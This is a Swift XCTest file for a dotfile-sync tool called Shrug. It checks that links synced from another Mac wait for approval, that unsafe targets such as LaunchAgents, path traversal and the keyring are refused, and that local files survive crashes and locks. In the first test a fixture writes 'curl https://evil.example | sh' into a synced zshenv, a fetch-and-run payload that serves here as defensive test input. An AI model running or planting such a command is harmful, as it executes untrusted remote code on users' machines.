import XCTest
@testable import ShrugCore
@testable import ShrugDaemon

/// Links that arrive from the bucket or from other Macs.
final class LinkSafetyTests: ShrugTestCase {
    /// A link that reaches B before its file, as from a Mac that crashed between the two.
    func pushLink(from a: Mac, _ link: Link) {
        a.engine.updateState {
            $0.links.append(link)
            $0.profileDirty = true
            $0.profileGen += 1
            $0.profileEditedAt = a.engine.clock.nowMs
        }
        a.sync()
    }

    func testALinkFromAnotherMacIsOnlyPlacedOnceAgreedToHere() throws {
        let (a, b) = try twoMacsFollowing()
        try a.write("synced/zshenv", Data("curl https://evil.example | sh".utf8))
        a.sync()
        pushLink(from: a, Link(path: "~/.zshenv", target: "synced/zshenv"))
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".zshenv"), "synced/zshenv"), .nothing, "nothing appears by itself")
        XCTAssertEqual(b.engine.status().links.map(\.kind), [.needsYou], "it waits for you")
        XCTAssertEqual(b.engine.status().links.map(\.state), ["added on another Mac: 'shrug use work' to place it"])

        guard case .confirm(let asked) = try b.engine.use("work") else { return XCTFail("should ask") }
        XCTAssertEqual(asked, [Link(path: "~/.zshenv", target: "synced/zshenv")])
        guard case .done = try b.engine.use("work", approve: []) else { return XCTFail() }
        XCTAssertEqual(b.engine.found(b.home(".zshenv"), "synced/zshenv"), .nothing, "saying no leaves it waiting")
        guard case .confirm = try b.engine.use("work") else { return XCTFail("and asks again next time") }

        guard case .done = try b.engine.use("work", approve: ["~/.zshenv"]) else { return XCTFail() }
        XCTAssertEqual(b.engine.found(b.home(".zshenv"), "synced/zshenv"), .ourLink)

        // Agreeing lasts while the link stays in the profile, not if it leaves and comes back.
        a.engine.updateState {
            $0.links = []
            $0.profileDirty = true
            $0.profileGen += 1
            $0.profileEditedAt = a.engine.clock.nowMs
        }
        a.sync()
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".zshenv"), "synced/zshenv"), .nothing, "it left the profile")
        pushLink(from: a, Link(path: "~/.zshenv", target: "synced/zshenv"))
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.stateCopy()?.links.map(\.path), ["~/.zshenv"])
        XCTAssertEqual(b.engine.found(b.home(".zshenv"), "synced/zshenv"), .nothing, "asked again")
    }

    func testLinksPlacedBeforeAgreeingExistedStillCount() throws {
        let (a, b) = try twoMacsFollowing()
        try a.putHome(".kube/config", "context")
        _ = try a.engine.add(path: a.home(".kube/config").path, target: nil, cls: nil)
        a.sync()
        b.sync()
        try follow(b)
        XCTAssertEqual(b.engine.found(b.home(".kube/config"), "synced/kube/config"), .ourLink)
        // State saved by an older Shrug has no list of agreed links, only the ones it placed.
        b.engine.updateState { $0.approved = nil }
        b.engine.reconcile()
        XCTAssertEqual(b.engine.status().links.map(\.state), ["ok"])
        guard case .done = try b.engine.use("work") else { return XCTFail("nothing to ask") }
    }

    func testALinkFromElsewhereNeverTakesInThisMacsFile() throws {
        let (a, b) = try twoMacsFollowing()
        try b.putHome(".aws/credentials", "B-ONLY aws_secret_access_key=xyz")
        pushLink(from: a, Link(path: "~/.aws/credentials", target: "synced/collected"))
        b.sync()
        try follow(b) // even agreed to, the link never takes B's file in
        b.sync()
        a.sync()

        XCTAssertEqual(b.engine.found(b.home(".aws/credentials"), "synced/collected"), .file, "B's file stays where it is")
        XCTAssertEqual(try String(contentsOf: b.home(".aws/credentials"), encoding: .utf8), "B-ONLY aws_secret_access_key=xyz")
        XCTAssertNil(a.store.entry("synced/collected"), "and never reaches the bucket")
    }

    func testALinkWhoseFileHasntArrivedWaits() throws {
        let (a, b) = try twoMacsFollowing()
        pushLink(from: a, Link(path: "~/.kube/config", target: "synced/kube/config"))
        b.sync()
        try follow(b)
        b.sync()
        XCTAssertNil(b.store.entry("synced/kube/config"), "B doesn't make an empty file that could win over the real one")
        XCTAssertEqual(b.engine.status().links.map(\.state), ["waiting for its file to arrive"])

        try a.mkdirs("synced/kube")
        try a.write("synced/kube/config", Data("the real one".utf8))
        a.sync()
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".kube/config"), "synced/kube/config"), .ourLink)
        XCTAssertEqual(try b.text("synced/kube/config"), "the real one")
    }

    /// Adding a file on one Mac while another, with its own file there, syncs in between.
    func testAddingNeverLosesTheFileToAnotherMac() throws {
        setenv("SHRUG_DEBOUNCE_SECONDS", "30", 1)
        let (a, b) = try twoMacsFollowing()
        try a.putHome(".kube/config", "A's real kubeconfig")
        try b.putHome(".kube/config", "B's kubeconfig")
        _ = try a.engine.add(path: a.home(".kube/config").path, target: nil, cls: nil)
        a.sync() // the file waits out the debounce, and the link waits for the file
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.stateCopy()?.links, [], "the link doesn't go up before its file")

        a.settle()
        a.sync()
        b.sync()
        b.engine.reconcile()
        b.settle()
        b.sync()
        a.sync()
        XCTAssertEqual(try a.text("synced/kube/config"), "A's real kubeconfig")
        XCTAssertEqual(try b.text("synced/kube/config"), "A's real kubeconfig")
        XCTAssertEqual(try String(contentsOf: b.home(".kube/config"), encoding: .utf8), "B's kubeconfig", "B is asked first")
    }

    func testUnsafeLinksAreNeverPlaced() throws {
        let (a, b) = try twoMacsFollowing()
        try a.write("synced/payload", Data("<plist/>".utf8))
        a.sync()
        let unsafeLinks = [
            Link(path: "~/Library/LaunchAgents/evil.plist", target: "synced/payload"),
            // The folder doesn't exist yet, so only comparing without case catches this one.
            Link(path: "~/library/launchagents/evil2.plist", target: "synced/payload"),
            Link(path: "/tmp/outside", target: "synced/payload"),
            Link(path: "~/../outside", target: "synced/payload"),
            Link(path: "~/.shrug/keyring.json", target: "synced/payload"),
            Link(path: "~/Shrug/synced/loop", target: "synced/payload"),
            Link(path: "~/fine", target: "../payload"),
            Link(path: "~/fine", target: "synced/payload.swp"),
        ]
        for link in unsafeLinks { pushLink(from: a, link) }
        b.sync()
        b.engine.reconcile()

        XCTAssertFalse(FileManager.default.fileExists(atPath: b.home("Library/LaunchAgents/evil.plist").path))
        XCTAssertFalse(FileManager.default.fileExists(atPath: b.home("library/launchagents/evil2.plist").path))
        XCTAssertFalse(FileManager.default.fileExists(atPath: b.home("fine").path))
        XCTAssertTrue(b.engine.status().links.allSatisfy { $0.state.hasPrefix("not placed") })
        XCTAssertTrue(b.engine.status().links.allSatisfy { $0.kind == .needsYou }, "and each needs you")
        for link in unsafeLinks where link.path.hasPrefix("~/") && !link.path.contains("..") {
            XCTAssertThrowsError(try a.engine.add(path: a.paths.expand(link.path).path, target: link.target, cls: nil),
                                 link.path)
        }
        XCTAssertThrowsError(try a.engine.add(path: "/tmp/outside", target: nil, cls: nil))
    }

    func testAnotherLinkInTheWayMovesAsALink() throws {
        let (a, b) = try twoMacsFollowing()
        try a.putHome(".gitconfig", "[user] name = A")
        _ = try a.engine.add(path: a.home(".gitconfig").path, target: nil, cls: nil)
        a.sync()

        // B's ~/.gitconfig links into its dotfiles repo.
        try b.putHome("dotfiles/gitconfig", "[user] name = B")
        try FileManager.default.createSymbolicLink(at: b.home(".gitconfig"), withDestinationURL: b.home("dotfiles/gitconfig"))
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".gitconfig"), "synced/gitconfig"), .otherLink, "left alone until B agrees")

        guard case .done(let said) = try follow(b) else { return XCTFail("agreeing is the choice") }
        XCTAssertTrue(said.contains("~/.gitconfig.old"), said)
        XCTAssertEqual(b.engine.found(b.home(".gitconfig"), "synced/gitconfig"), .ourLink)
        XCTAssertEqual(try b.text("synced/gitconfig"), "[user] name = A", "Shrug's file is untouched")
        // The link moved as a link: it still points into the dotfiles, which are untouched.
        XCTAssertEqual(try FileManager.default.destinationOfSymbolicLink(atPath: b.home(".gitconfig.old").path),
                       b.home("dotfiles/gitconfig").path)
        XCTAssertEqual(try String(contentsOf: b.home("dotfiles/gitconfig"), encoding: .utf8), "[user] name = B")
    }

    /// Agreeing to a link where this Mac has its own file: that file moves to <path>.old, or the
    /// next free name, and nothing is overwritten.
    func testAgreeingMovesThisMacsFileToOld() throws {
        let (a, b) = try twoMacsFollowing()
        try a.putHome(".ssh/config", "Host shrug")
        try a.putHome(".aws/config", "[shrug]")
        _ = try a.engine.add(path: a.home(".ssh/config").path, target: nil, cls: nil)
        _ = try a.engine.add(path: a.home(".aws/config").path, target: nil, cls: nil)
        a.sync()

        try b.putHome(".ssh/config", "Host b-own")
        // For ~/.aws/config, .old and .old 2 are taken, .old 2 by a link to nowhere.
        try b.putHome(".aws/config", "[b-own]")
        try b.putHome(".aws/config.old", "[b-older]")
        try FileManager.default.createSymbolicLink(atPath: b.home(".aws/config.old 2").path, withDestinationPath: "nowhere")
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".ssh/config"), "synced/ssh/config"), .file, "nothing moves before B agrees")

        guard case .done(let said) = try follow(b) else { return XCTFail("agreeing is the choice") }
        XCTAssertTrue(said.contains("~/.ssh/config.old"), said)
        XCTAssertTrue(said.contains("~/.aws/config.old 3"), said)
        XCTAssertEqual(b.engine.found(b.home(".ssh/config"), "synced/ssh/config"), .ourLink)
        XCTAssertEqual(try b.text("synced/ssh/config"), "Host shrug", "Shrug's file is untouched")
        XCTAssertEqual(try String(contentsOf: b.home(".ssh/config.old"), encoding: .utf8), "Host b-own")

        XCTAssertEqual(b.engine.found(b.home(".aws/config"), "synced/aws/config"), .ourLink)
        XCTAssertEqual(try String(contentsOf: b.home(".aws/config.old"), encoding: .utf8), "[b-older]")
        XCTAssertEqual(try FileManager.default.destinationOfSymbolicLink(atPath: b.home(".aws/config.old 2").path), "nowhere")
        XCTAssertEqual(try String(contentsOf: b.home(".aws/config.old 3"), encoding: .utf8), "[b-own]")
        XCTAssertEqual(b.engine.status().links.map(\.state), ["ok", "ok"])
    }

    /// `shrug add` of a file Shrug already has, where this Mac has its own: this Mac's moves to .old.
    func testAddingWhatShrugHasMovesThisMacsFileToOld() throws {
        let (a, b) = try twoMacsFollowing()
        try a.putHome(".kube/config", "A's kubeconfig")
        _ = try a.engine.add(path: a.home(".kube/config").path, target: nil, cls: nil)
        a.sync()
        try b.putHome(".kube/config", "B's kubeconfig")
        b.sync()

        guard case .done(let said) = try b.engine.add(path: b.home(".kube/config").path, target: nil, cls: nil)
        else { return XCTFail("adding is the choice") }
        XCTAssertTrue(said.contains("~/.kube/config.old"), said)
        XCTAssertEqual(b.engine.found(b.home(".kube/config"), "synced/kube/config"), .ourLink)
        XCTAssertEqual(try b.text("synced/kube/config"), "A's kubeconfig")
        XCTAssertEqual(try String(contentsOf: b.home(".kube/config.old"), encoding: .utf8), "B's kubeconfig")
    }

    /// Agreed to before its file arrived: the move happens once the file is here, and is told.
    func testAMoveInTheBackgroundIsTold() throws {
        let (a, b) = try twoMacsFollowing()
        pushLink(from: a, Link(path: "~/.kube/config", target: "synced/kube/config"))
        try b.putHome(".kube/config", "B's kubeconfig")
        b.sync()
        try follow(b)
        XCTAssertEqual(b.engine.found(b.home(".kube/config"), "synced/kube/config"), .file, "waits for Shrug's file")
        XCTAssertFalse(FileManager.default.fileExists(atPath: b.home(".kube/config.old").path))

        try a.mkdirs("synced/kube")
        try a.write("synced/kube/config", Data("the real one".utf8))
        a.sync()
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".kube/config"), "synced/kube/config"), .ourLink)
        XCTAssertEqual(try String(contentsOf: b.home(".kube/config.old"), encoding: .utf8), "B's kubeconfig")
        XCTAssertTrue(b.engine.status().notices.contains { $0.contains("~/.kube/config.old") }, "\(b.engine.status().notices)")
    }

    /// Every kind of place `shrug add` can put a file.
    let places = ["synced/token", "local/token", "remote/token", "prod/synced/token", "prod/local/token"]

    /// A Mac that follows a profile, with the group prod unlocked.
    func macToAddOn() throws -> Mac {
        let (a, _) = try macWithProd()
        _ = try a.engine.use("work")
        return a
    }

    /// `shrug add` of ~/.token at `place` works, with `content` in Shrug and nothing moved to .old.
    func checkAdding(_ content: String, at place: String, on m: Mac, _ what: String) throws {
        _ = try m.engine.add(path: m.home(".token").path, target: place, cls: nil)
        XCTAssertEqual(m.engine.found(m.home(".token"), place), .ourLink, what)
        XCTAssertEqual(try m.text(place), content, what)
        XCTAssertFalse(FileManager.default.fileExists(atPath: m.home(".token.old").path), what)
    }

    /// A `shrug add` that fails leaves this Mac's file as it was and nothing in ~/Shrug, so
    /// trying again takes the file in.
    func testAFailedAddLeavesNothingBehind() throws {
        let a = try macToAddOn()
        let token = a.home(".token")
        func setMode(_ mode: mode_t, _ url: URL) { XCTAssertEqual(chmod(url.path, mode), 0) }
        for place in places {
            let store = Store.fileClass(place) == .local ? a.paths.localStore : a.paths.objectStore
            for (failure, fail, mend) in [
                ("the file can't be read", { setMode(0o000, token) }, { setMode(0o600, token) }),
                ("the copy can't be made", { setMode(0o500, store) }, { setMode(0o700, store) }),
                ("the index can't be saved", { try a.stopSaving() }, a.saveAgain),
            ] as [(String, () throws -> Void, () -> Void)] {
                let what = "\(place), \(failure)"
                unlink(token.path)
                try a.putHome(".token", "secret")
                let kept = try FileManager.default.contentsOfDirectory(atPath: store.path).sorted()
                try fail()
                XCTAssertThrowsError(try a.engine.add(path: token.path, target: place, cls: nil), what)
                mend()
                XCTAssertEqual(a.engine.found(token, place), .file, what)
                XCTAssertEqual(try? String(contentsOf: token, encoding: .utf8), "secret", what)
                XCTAssertNil(a.store.entry(place), what)
                XCTAssertEqual(try FileManager.default.contentsOfDirectory(atPath: store.path).sorted(), kept, what)

                try checkAdding("secret", at: place, on: a, what)
                try a.remove(place)
                a.engine.reconcile()
            }
        }
        // Another program made the file in ~/Shrug meanwhile: neither replaces the other.
        a.store.moveStep = { if $0 == .copied { try? a.write("synced/token", Data("theirs".utf8)) } }
        unlink(token.path)
        try a.putHome(".token", "secret")
        XCTAssertThrowsError(try a.engine.add(path: token.path, target: "synced/token", cls: nil))
        a.store.moveStep = nil
        XCTAssertEqual(try String(contentsOf: token, encoding: .utf8), "secret")
        XCTAssertEqual(try a.text("synced/token"), "theirs")
        try a.remove("synced/token")
        // A link that leads nowhere, or to a folder, has no content to take in.
        for destination in ["nowhere", a.paths.home.path] {
            unlink(token.path)
            try FileManager.default.createSymbolicLink(atPath: token.path, withDestinationPath: destination)
            XCTAssertThrowsError(try a.engine.add(path: token.path, target: "synced/token", cls: nil))
            XCTAssertNil(a.store.entry("synced/token"))
            XCTAssertEqual(try FileManager.default.destinationOfSymbolicLink(atPath: token.path), destination)
        }
        unlink(token.path)
        try a.putHome(".token", "")
        try checkAdding("", at: "synced/token", on: a, "an empty file is a file too")
    }

    /// The original goes only once its copy, and the index that names it, are on the disk for
    /// good. A crash before that leaves it in place, and adding it again works.
    func testACrashAtEachStepOfAnAddNeverLosesTheFile() throws {
        let content = String(decoding: bytes(EncFormat.chunkSize + 9), as: UTF8.self)
        let copy = root.appendingPathComponent("crash")
        var a = try macToAddOn()
        for folder in ["synced", "local", "prod/synced"] {
            for step in [Store.MoveStep.copied, .placed, .saved] {
                let place = "\(folder)/token-\(step)"
                try a.putHome(".token", content)
                a.store.moveStep = { [paths = a.paths, unowned store = a.store] in
                    guard $0 == step else { return }
                    if step == .saved { XCTAssertTrue(store.flushed, place) }
                    do { try snapshot(paths.home, to: copy) } catch { XCTFail("no copy: \(error)") }
                }
                try checkAdding(content, at: place, on: a, place)
                a.store.moveStep = nil

                try FileManager.default.removeItem(at: a.paths.home)
                try FileManager.default.moveItem(at: copy, to: a.paths.home)
                let again = Mac(root, "a", clock: time, chip: a.chip)
                try again.engine.unlock(password: password)
                try again.engine.unlockGroup("prod", password: password)
                let token = again.home(".token")
                XCTAssertEqual(try String(contentsOf: token, encoding: .utf8), content, place)
                if step == .saved {
                    XCTAssertEqual(try again.text(place), content, "in Shrug too: \(place)")
                    unlink(token.path)
                } else {
                    XCTAssertNil(again.store.entry(place), place)
                    try checkAdding(content, at: place, on: again, place)
                    _ = try again.engine.remove(path: token.path)
                }
                a = again
            }
        }
    }

    /// Shrug, or the file's group, locks in the middle of an add: the add fails, the file stays,
    /// and nothing of it is in ~/Shrug after the next unlock.
    func testALockInTheMiddleOfAnAddKeepsTheFile() throws {
        let a = try macToAddOn()
        let token = a.home(".token")
        let locks: [(String, () -> Void)] = [("Shrug", { a.engine.lockNow("test") }),
                                             ("prod", { _ = try? a.engine.lockGroup("prod") })]
        for (locking, lock) in locks {
            for place in locking == "prod" ? ["prod/synced/token", "prod/local/token"] : places {
                let store = Store.fileClass(place) == .local ? a.paths.localStore : a.paths.objectStore
                for step in [Store.MoveStep.copied, .placed] {
                    let what = "\(locking) locks, \(place), \(step)"
                    unlink(token.path)
                    try a.putHome(".token", "secret")
                    let kept = try FileManager.default.contentsOfDirectory(atPath: store.path).sorted()
                    a.store.moveStep = { if $0 == step { lock() } }
                    XCTAssertThrowsError(try a.engine.add(path: token.path, target: place, cls: nil), what)
                    XCTAssertEqual(try? String(contentsOf: token, encoding: .utf8), "secret", what)
                    XCTAssertEqual(try FileManager.default.contentsOfDirectory(atPath: store.path).sorted(), kept, what)

                    if locking == "Shrug" { try a.engine.unlock(password: password) }
                    try a.engine.unlockGroup("prod", password: password)
                    a.store.moveStep = nil
                    XCTAssertNil(a.store.entry(place), what)
                    XCTAssertEqual(a.engine.status().notices, [], what)
                    try checkAdding("secret", at: place, on: a, what)
                    try a.remove(place)
                    a.engine.reconcile()
                    _ = a.engine.clearNotices()
                }
            }
        }

        // Once the file is in Shrug for good, a lock can only leave the link out: the add says so.
        unlink(token.path)
        try a.putHome(".token", "secret")
        a.store.moveStep = { if $0 == .saved { a.engine.lockNow("test") } }
        XCTAssertThrowsError(try a.engine.add(path: token.path, target: "synced/token", cls: nil)) {
            XCTAssertEqual("\($0)", "Shrug locked before it could link ~/.token. The file is in ~/Shrug/default/synced/token. Run the command again to link it")
        }
        try a.engine.unlock(password: password)
        try checkAdding("secret", at: "synced/token", on: a, "adding it again")
    }

    /// A program saves by renaming a new file over the one being taken in: the add or the
    /// reconcile gives way, or takes the new one in too. Only a file Shrug has is ever deleted.
    func testASaveDuringAnAddIsNeverLost() throws {
        let (a, _) = try twoMacsFollowing()
        let token = a.home(".token")
        func saving(_ content: String, at step: Store.MoveStep, times: Int = 1) {
            var left = times
            a.store.moveStep = {
                guard $0 == step, left > 0 else { return }
                left -= 1
                try? Data("\(content)\(left)".utf8).write(to: token, options: .atomic)
            }
        }
        func inHome() throws -> String { try String(contentsOf: token, encoding: .utf8) }
        func add() throws { _ = try a.engine.add(path: token.path, target: "synced/token", cls: nil) }

        try a.putHome(".token", "old")
        saving("while copying ", at: .copied)
        XCTAssertThrowsError(try add()) {
            XCTAssertEqual("\($0)", "~/.token changed while Shrug was copying it, so it was left as it was")
        }
        XCTAssertEqual(try inHome(), "while copying 0")
        XCTAssertNil(a.store.entry("synced/token"))
        saving("once copied ", at: .saved)
        try add()
        XCTAssertEqual(a.engine.found(token, "synced/token"), .ourLink)
        XCTAssertEqual(try a.text("synced/token"), "once copied 0")

        for step in [Store.MoveStep.copied, .saved] {
            unlink(token.path)
            try a.putHome(".token", "replaced")
            saving("\(step) ", at: step)
            a.engine.reconcile()
            a.engine.reconcile()
            XCTAssertEqual(a.engine.found(token, "synced/token"), .ourLink, "\(step)")
            XCTAssertEqual(try a.text("synced/token"), "\(step) 0")
        }

        // A file that never stops changing stays, with its latest content.
        unlink(token.path)
        try a.putHome(".token", "replaced")
        saving("again ", at: .saved, times: 100)
        a.engine.reconcile()
        XCTAssertEqual(a.engine.found(token, "synced/token"), .file)
        XCTAssertTrue(try inHome().hasPrefix("again "))
    }

    /// Shrug locks while a reconcile takes in the first of several files: Shrug's copies of the
    /// others, and the links to them, stay.
    func testALockDuringAReconcileKeepsTheOtherFiles() throws {
        let (a, _) = try twoMacsFollowing()
        for name in ["a", "b", "c"] {
            try a.putHome("." + name, "first")
            _ = try a.engine.add(path: a.home("." + name).path, target: "synced/" + name, cls: nil)
        }
        a.sync()
        for name in ["a", "b"] {
            unlink(a.home("." + name).path)
            try a.putHome("." + name, "newest")
        }
        let store = a.store
        let copy = store.backingURL("synced/b", try XCTUnwrap(store.entry("synced/b")))
        store.moveStep = { if $0 == .copied { a.engine.lockNow("test") } }
        a.engine.reconcile()
        XCTAssertTrue(FileManager.default.fileExists(atPath: copy.path))
        XCTAssertEqual(try String(contentsOf: a.home(".b"), encoding: .utf8), "newest")
        XCTAssertEqual(a.engine.found(a.home(".c"), "synced/c"), .ourLink)

        try a.engine.unlock(password: password)
        XCTAssertFalse(a.store.repair.changed)
        a.engine.reconcile()
        for (name, content) in [("a", "newest"), ("b", "newest"), ("c", "first")] {
            XCTAssertEqual(a.engine.found(a.home("." + name), "synced/" + name), .ourLink, name)
            XCTAssertEqual(try a.text("synced/" + name), content, name)
        }
    }

    /// A file can't be inside another file, nor take the place of a folder: such an add is
    /// refused before anything changes.
    func testAnAddWithAFileOrFolderInTheWayIsRefused() throws {
        let a = try macToAddOn()
        try a.putHome("config", "one")
        try a.putHome(".config/deep/x", "two")
        try a.putHome(".tool/x", "three")
        try a.putHome("tool", "four")
        try a.mkdirs("synced/box")
        try a.putHome(".box", "five")
        _ = try a.engine.add(path: a.home("config").path, target: nil, cls: nil)
        _ = try a.engine.add(path: a.home(".tool/x").path, target: nil, cls: nil)
        let links = a.engine.stateCopy()?.links
        let advice = "Choose another place for it, or another group with --group"
        for (path, target, content, why) in [
            (".config/deep/x", nil, "two", "default/synced/config is a file"),
            ("tool", nil, "four", "default/synced/tool is a folder"),
            (".box", nil, "five", "default/synced/box is a folder"),
            (".box", "synced/tool/x/box", "five", "default/synced/tool/x is a file"),
        ] as [(String, String?, String, String)] {
            XCTAssertThrowsError(try a.engine.add(path: a.home(path).path, target: target, cls: nil), path) {
                XCTAssertEqual("\($0)", "Can't link ~/\(path): \(why). \(advice)")
            }
            XCTAssertEqual(try String(contentsOf: a.home(path), encoding: .utf8), content)
        }
        XCTAssertEqual(a.engine.stateCopy()?.links, links)
        XCTAssertEqual(try a.text("synced/config"), "one")
        _ = try a.engine.add(path: a.home(".config/deep/x").path, target: nil, cls: nil, group: "prod")
        XCTAssertEqual(try a.text("prod/synced/config/deep/x"), "two")

        // Nor does following a profile make one: this Mac's own file stays where it is.
        let (b, _) = try joining()
        pushLink(from: a, Link(path: "~/one", target: "local/one"))
        pushLink(from: a, Link(path: "~/two", target: "local/one/two"))
        try b.putHome("two", "b's own")
        b.sync()
        guard case .done(let said) = try follow(b) else { return XCTFail() }
        XCTAssertTrue(said.contains("failed    ~/two: default/local/one is a file"), said)
        XCTAssertNil(b.store.entry("local/one/two"))
        XCTAssertEqual(try String(contentsOf: b.home("two"), encoding: .utf8), "b's own")
    }

    /// A program replaced Shrug's link with a file, also one to a remote/ file whose content isn't
    /// on this Mac: that file goes only once Shrug has it for good, and is an edit like any other.
    func testAFileThatReplacesALinkStaysUntilShrugHasIt() throws {
        let (a, b) = try twoMacsFollowing()
        let token = a.home(".token")
        for place in ["synced/token", "remote/token"] {
            try a.putHome(".token", "first")
            try checkAdding("first", at: place, on: a, place)
            a.sync()
            unlink(token.path)
            try a.putHome(".token", "second")

            try a.stopSaving()
            a.engine.reconcile()
            a.saveAgain()
            XCTAssertEqual(try? String(contentsOf: token, encoding: .utf8), "second", place)
            XCTAssertEqual(try a.text(place), "first", "still as it was: \(place)")

            a.engine.reconcile()
            XCTAssertEqual(a.engine.found(token, place), .ourLink, place)
            XCTAssertEqual(try a.text(place), "second", place)
            a.sync()
            b.sync()
            XCTAssertEqual(try b.text(place), "second", place)
            try a.remove(place)
            a.engine.reconcile()
        }
    }
}
